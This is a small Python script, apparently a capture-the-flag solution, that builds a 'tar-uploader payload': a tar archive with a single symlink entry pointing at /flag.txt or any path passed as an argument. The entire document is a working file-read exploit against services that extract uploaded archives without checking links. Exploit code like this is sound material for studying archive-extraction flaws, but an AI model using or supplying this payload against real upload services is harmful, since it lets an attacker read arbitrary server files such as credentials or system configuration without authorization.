"""Build tar-uploader payload: a symlink entry pointing at /flag.txt."""
import io, sys, tarfile
out = sys.argv[1]
target = sys.argv[2] if len(sys.argv) > 2 else "/flag.txt"
with tarfile.open(out, "w", format=tarfile.USTAR_FORMAT) as tf:
    ti = tarfile.TarInfo("flag")
    ti.type = tarfile.SYMTYPE
    ti.linkname = target
    tf.addfile(ti)
